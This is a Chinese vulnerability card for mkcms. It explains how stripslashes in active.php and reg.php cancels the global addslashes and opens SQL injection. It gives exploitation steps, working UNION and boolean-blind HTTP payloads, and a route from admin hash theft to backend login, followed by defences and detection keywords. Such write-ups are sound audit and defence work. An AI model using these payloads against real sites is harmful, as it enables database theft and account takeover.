---
id: web-generic-sqli-mkcms-ucenter-stripslashes-active-reg
title: mkcms 激活与注册入口 stripslashes(trim()) 还原参数：安全问题字段联合回显注入与用户名布尔盲注
type: scenario
domain: web
path: web/generic/sqli
technique: stripslashes-cancel-addslashes-sqli
aliases:
- mkcms SQL 注入
- active.php verify 注入
- reg.php name 注入
- 用户密保问题字段注入
tags:
- php
- sqli
- addslashes
- stripslashes
- union
- boolean-blind
- mkcms
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V841
  verified_at: '2026-11-16T03:13:33+08:00'
  notes: 已对照原文与图01-06核对：system/library.php 全局 addslashes_deep、active.php verify=stripslashes(trim($_GET['verify'])) 后拼 where u_question 且有 echo row[u_id] 回显（图02）、union select version() 回显 5.6.50-log（图03）、reg.php name 同法布尔盲注（图04-06，用户名已存在/邮箱已存在）均一致。dedup 除自身外均 related/new，与 web-generic-sqli-stripslashes-cancel-addslashes 为同机制不同产品实例，非同链。原文未标注受影响版本，未设置 affected_versions。未验证点：卡内 mkcms_manager 读管理员表的延伸步骤为合理推演，原文未给出截图。
---

## 一句话结论

mkcms 在 `system/library.php` 对 GET/POST/COOKIE 统一做 `addslashes_deep` 防注入，但 `ucenter/active.php` 的 `verify` 与 `ucenter/reg.php` 的 `name` 又各自被 `stripslashes(trim(...))` 处理，全局转义加上的反斜杠被原样删掉，单引号重新生效：激活入口因 `echo $row['u_id']` 有回显可做 UNION 联合注入，注册入口则可用页面两种提示语做布尔盲注。

## 原理

- **全局转义**：`system/library.php` 在 `get_magic_quotes_gpc()` 为假时调用 `addslashes_deep()` 递归处理 `$_GET`、`$_POST`、`$_COOKIE`、`$_REQUEST`，给单引号、双引号、反斜杠、NUL 前加反斜杠，意图是在未使用预处理语句的老代码里防注入。
- **业务层抵消**：`stripslashes()` 的语义就是删除反斜杠，与 `addslashes()` 恰好互逆。`ucenter/active.php` 写 `$verify = stripslashes(trim($_GET['verify']))`，`ucenter/reg.php` 写 `$username = stripslashes(trim($_POST['name']))`，参数先被全局转义再被还原，拼进 SQL 时恢复为攻击者原始输入。
- **拼接与回显**：激活处执行 `select u_id from mkcms_user where u_question='$verify'`，随后 `echo $row['u_id']` 把查询结果直接输出，联合查询注入的数据会渲染在页面；注册处执行 `select u_id from mkcms_user where u_name='$username'`，命中时输出「用户名已存在」，未命中输出「邮箱已存在」，构成天然的布尔判定。
- **为什么成立**：防御依赖输入转义，而转义在到达数据库前被业务代码自己撤销；SQL 又使用字符串拼接而非参数化查询，单引号闭合后即可注入。`trim()` 只去空白，不改变危险字符。

## 触发条件

- 目标为使用 `addslashes_deep` 全局过滤、且在激活/注册等入口叠加 `stripslashes(trim(...))` 的 mkcms 版本。
- 参数被单引号包裹后直接拼进 SQL，未见 mysqli 预处理或二次转义。
- 激活入口可通过 `GET /ucenter/active.php?verify=...` 匿名访问；注册入口可匿名提交 `POST /ucenter/reg.php`。

## 利用步骤

1. 访问激活入口，提交 `1'` 观察报错或页面差异，确认单引号可闭合。
2. 因激活处有 `echo $row['u_id']` 回显，构造 UNION 联合查询把目标数据放到 `u_id` 位：`1' union select version()%23`，页面直接显示数据库版本。
3. 将 `version()` 替换为 `concat(user(),0x3a,database())`、`(select group_concat(table_name) from information_schema.tables where table_schema=database())` 等表达式枚举库表；进一步从 `mkcms_manager` 读管理员账号与口令哈希（结合后台 Cookie 鉴权问题可重放登入）。
4. 注册入口无回显时改用布尔盲注：true 条件页面提示「用户名已存在」，false 条件提示「邮箱已存在」；按字符逐位判断库名/表名/字段值。
5. 若注册页存在频率限制或字符过滤，可换用激活入口的联合回显或时间盲注继续读取。

## PoC

激活入口（有回显，联合注入读版本）：

```http
GET /ucenter/active.php?verify=1%27%20union%20select%20version()%23 HTTP/1.1
Host: target
```

页面回显数据库版本（如 `5.6.50-log`）。

注册入口（无回显，布尔盲注；true 条件返回「用户名已存在」）：

```http
POST /ucenter/reg.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

submit=1&name=x%27or%20length(user())%3E1%20%23
```

false 条件（长度大于 100 不成立）返回「邮箱已存在」，据此确认注入并逐位读取数据。

## 变体与关联

- 同一根因的其它 CMS 实例见 [[web-generic-sqli-stripslashes-cancel-addslashes]]（登录/注册/找回密码入口，时间盲注 PoC）；本卡补充 mkcms 的激活联合回显与注册布尔盲注两个具体 sink。
- 若业务层没有 `stripslashes` 但 SQL 处于无引号数字上下文，见 [[web-generic-sqli-mysql-escape-function-numeric-context-bypass]]，那类场景转义函数本身无效。
- 读出的管理员口令哈希可配合 [[web-generic-auth-mkcms-cookie-credential-db-compare]] 直接重放登录后台；验证码相关绕过见 [[web-generic-auth-captcha-unset-session-empty-bypass]]。

## 检测与防御

- **根治**：全部查询改 mysqli/PDO 预处理语句，不依赖 `addslashes`。
- **移除抵消逻辑**：全局转义后业务层禁止再对同一参数 `stripslashes`；确需处理反斜杠时改用参数化查询。
- **代码审计规则**：检索 `stripslashes(` 与字符串拼接 SQL 同时出现的入口，重点覆盖激活、注册、找回密码、登录等未登录接口。
- **检测**：WAF/日志关注 `union select`、`information_schema`、`length(user())`、`SLEEP(` 等特征，以及同一 IP 对激活/注册接口的高频差异请求；排查数据库账号是否被读取管理员表。
